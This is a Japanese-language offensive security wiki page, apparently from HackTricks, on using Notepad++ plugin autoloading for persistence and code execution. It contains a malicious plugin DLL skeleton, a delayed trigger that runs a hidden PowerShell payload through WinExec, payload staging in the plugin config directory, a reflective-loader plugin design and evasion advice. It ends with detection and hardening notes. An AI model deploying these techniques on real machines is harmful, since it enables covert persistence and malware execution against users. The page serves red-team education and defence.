# <span class="translation-source-anchor" id="notepad-plugin-autoload-persistence--execution"></span>Notepad++ プラグインの自動読み込みによる永続化と実行

{{#include ../../banners/hacktricks-training.md}}

Notepad++ は起動時に、`plugins` のサブフォルダー内で見つかったすべてのプラグイン DLL を**自動読み込み**します。悪意のあるプラグインを**書き込み可能な Notepad++ のインストール先**に配置すると、エディターを起動するたびに `notepad++.exe` 内でコードが実行されます。これは**永続化**、目立たない**初期実行**、またはエディターを昇格した権限で起動した場合の**プロセス内ローダー**として悪用できます。<sup>[[1]](#references)</sup>

**Notepad++ 7.6 以降**では、手動インストール時に想定される構成は**プラグインごとに 1 つのサブフォルダー**です（`plugins\<PluginName>\<PluginName>.dll`）。**ポータブルモード**（`notepad++.exe` と同じ場所に `doLocalConf.xml` がある場合）では、アプリケーション全体がそのディレクトリ内に置かれます。そのため、コピーされた管理ツール一式は、ユーザーが書き込み可能な実行場所になりやすいです。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="writable-plugin-locations"></span>書き込み可能なプラグインの配置場所

- 標準インストール：`C:\Program Files\Notepad++\plugins\<PluginName>\<PluginName>.dll`（通常、書き込みには管理者権限が必要）。<sup>[[1]](#references)</sup>
- 低権限の利用者が書き込める選択肢：<sup>[[1]](#references)</sup>
  - ユーザーが書き込み可能なフォルダーで**ポータブル版 Notepad++** を使用する。
  - `C:\Program Files\Notepad++` をユーザーが管理するパス（例：`%LOCALAPPDATA%\npp\`）にコピーし、そこから `notepad++.exe` を実行する。
  - `doLocalConf.xml` を含み、`Program Files` の外にある**管理ツール一式**、展開済み ZIP のコピー、またはヘルプデスク用ツールキットを探す。
- 各プラグインは `plugins` 内の専用サブフォルダーに置かれ、起動時に自動読み込みされます。メニュー項目は**プラグイン**の下に表示されます。<sup>[[2]](#references)</sup>

迅速なトリアージ：

```cmd
where /r C:\ notepad++.exe 2>nul
for /d %D in ("%ProgramFiles%\Notepad++" "%ProgramFiles(x86)%\Notepad++" "%LOCALAPPDATA%\*notepad*" "%USERPROFILE%\Desktop\*notepad*") do @if exist "%~fD\plugins" echo [*] %~fD
icacls "C:\Program Files\Notepad++\plugins" 2>nul
```

## <span class="translation-source-anchor" id="plugin-load-points-execution-primitives"></span>プラグインの読み込みポイント（実行プリミティブ）
Notepad++ は特定の**エクスポート関数**を想定しています。これらは初期化中にすべて呼び出されるため、複数の実行ポイントになります。<sup>[[1]](#references)</sup>
- **`DllMain`** — DLL の読み込み直後に実行されます（最初の実行ポイント）。
- **`setInfo(NppData)`** — Notepad++ のハンドルを渡すため、読み込み時に 1 回呼び出されます。通常、メニュー項目を登録する場所です。
- **`getName()`** — メニューに表示されるプラグイン名を返します。
- **`getFuncsArray(int *nbF)`** — メニューコマンドを返します。空の場合でも、起動時に呼び出されます。
- **`beNotified(SCNotification*)`** — Notepad++ / Scintilla のイベントを受け取ります（ユーザー操作やエディターイベントまでペイロードの実行を遅らせるのに有用です）。
- **`messageProc(UINT, WPARAM, LPARAM)`** — メッセージハンドラーです。大きなデータのやり取りに適しています。
- **`isUnicode()`** — 読み込み時に確認される互換性フラグです。

ほとんどのエクスポート関数は**スタブ**として実装できます。自動読み込み時に `DllMain` または上記のコールバックから実行できます。

## <span class="translation-source-anchor" id="minimal-malicious-plugin-skeleton"></span>最小限の悪意あるプラグインのひな型
想定されるエクスポートを備えたDLLをコンパイルし、書き込み可能なNotepad++フォルダー内の`plugins\\MyNewPlugin\\MyNewPlugin.dll`に配置します:<sup>[[1]](#references)</sup>

```c
BOOL APIENTRY DllMain(HMODULE h, DWORD r, LPVOID) { if (r == DLL_PROCESS_ATTACH) MessageBox(NULL, TEXT("Hello from Notepad++"), TEXT("MyNewPlugin"), MB_OK); return TRUE; }
extern "C" __declspec(dllexport) void setInfo(NppData) {}
extern "C" __declspec(dllexport) const TCHAR *getName() { return TEXT("MyNewPlugin"); }
extern "C" __declspec(dllexport) FuncItem *getFuncsArray(int *nbF) { *nbF = 0; return NULL; }
extern "C" __declspec(dllexport) void beNotified(SCNotification *) {}
extern "C" __declspec(dllexport) LRESULT messageProc(UINT, WPARAM, LPARAM) { return TRUE; }
extern "C" __declspec(dllexport) BOOL isUnicode() { return TRUE; }
```

1. DLLをビルドします（Visual Studio/MinGW）。
2. `plugins`の下にプラグイン用サブフォルダーを作成し、その中にDLLを置きます。
3. Notepad++を再起動すると、DLLが自動的に読み込まれ、`DllMain`と後続のコールバックが実行されます。

## <span class="translation-source-anchor" id="low-noise-trigger-pattern-via-benotified"></span>`beNotified`を使った目立ちにくいトリガーパターン
OPSEC上、多くのペイロードは`DllMain`から**実行しない**ほうがよいでしょう。より目立ちにくいパターンは、プラグインを正常に読み込ませてから、**起動完了**、**バッファーのアクティブ化**、**最初の文字入力**など、現実的なエディターイベントの後にのみ実行することです。

```c
static bool fired = false;
extern "C" __declspec(dllexport) void beNotified(SCNotification *n) {
  if (fired) return;
  if (n->nmhdr.code == NPPN_READY ||
      n->nmhdr.code == NPPN_BUFFERACTIVATED ||
      n->nmhdr.code == SCN_CHARADDED) {
    fired = true;
    WinExec("powershell -w hidden -nop -c <payload>", SW_HIDE);
  }
}
```

これは、目立つ`DllMain`ビーコンよりも、公に発表された攻撃的な研究の内容に合致しています。DLLは起動時に自動読み込みされますが、悪意ある動作はNotepad++が実際に使用されているように見えるまで遅延されます。

## <span class="translation-source-anchor" id="using-the-plugin-config-directory-as-secondary-storage"></span>セカンダリストレージとしてプラグイン設定ディレクトリを使用する
Notepad++は`NPPM_GETPLUGINSCONFIGDIR`を公開しており、これは**現在のユーザーのプラグイン設定ディレクトリ**を返します。<sup>[[3]](#references)</sup> 悪意あるプラグインはこれを利用して、ディスク上のDLLを最小限に保ちながら、暗号化された設定を保存できます。また、通常のプラグイン状態に紛れ込むパスに、ステージ済みペイロードやタスキングファイルを保存できます。

```c
wchar_t cfg[MAX_PATH] = {0};
SendMessage(nppData._nppHandle, NPPM_GETPLUGINSCONFIGDIR, MAX_PATH, (LPARAM)cfg);
// Example result: %AppData%\Notepad++\plugins\config
```

運用面では、次のような場合に便利です:
- 自動読み込みされる小さなブートストラップDLL;
- メインのプラグインバイナリに再度手を加えずに、ユーザーごとのタスキングを行う;
- **自動読み込みのトリガー**と、より大きな第2段階を分離する。

## <span class="translation-source-anchor" id="reflective-loader-plugin-pattern"></span>リフレクティブローダー・プラグインのパターン
武器化したプラグインは、Notepad++を**リフレクティブDLLローダー**に変えることができます:<sup>[[1]](#references)</sup>
- 最小限のUI/メニュー項目（例: "LoadDLL"）を表示する。
- ペイロードDLLを取得するための**ファイルパス**または**URL**を受け取る。
- DLLを現在のプロセスにリフレクティブにマッピングし、エクスポートされたエントリポイント（取得したDLL内のローダー関数など）を呼び出す。
- 利点: 新しいローダーを起動する代わりに、無害に見えるGUIプロセスを再利用できます。ペイロードは`notepad++.exe`の整合性レベルを引き継ぎます（昇格されたコンテキストを含む）。
- トレードオフ: **署名のないプラグインDLL**をディスクに配置すると目立ちます。実用的な別案として、自動読み込みされるプラグインはスタブとしてのみ使い、本物のインプラントは暗号化して別の場所にステージングしておく方法があります。

## <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>検出と強化に関する注意事項
- **Notepad++のプラグインディレクトリへの書き込み**をブロックまたは監視します（ユーザープロファイル内のポータブル版も対象）。フォルダーアクセスの制御またはアプリケーションの許可リストを有効にします。
- `plugins`配下の**新しい未署名DLL**、ポータブル版Notepad++のディレクトリ構成の変更、および`notepad++.exe`からの通常とは異なる**子プロセスの起動やネットワークアクティビティ**を検知して警告します。
- 正規のプラグインをベースラインとして設定し、通常のNotepad++プラグインインターフェースをエクスポートする一方で、シェルやPowerShellを起動したり、ネットワークビーコンを送信したりする新しいDLLを調査します。
- プラグインのインストールは**Plugins Admin**経由のみに限定し、信頼できないパスからのポータブル版の実行を制限します。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [TrustedSec - Notepad++のプラグイン：プラグとペイロード](https://trustedsec.com/blog/notepad-plugins-plug-and-payload)
- [2] [Notepad++ユーザーマニュアル - プラグイン](https://npp-user-manual.org/docs/plugins/)
- [3] [Notepad++ユーザーマニュアル - プラグイン通信](https://npp-user-manual.org/docs/plugin-communication/)

{{#include ../../banners/hacktricks-training.md}}
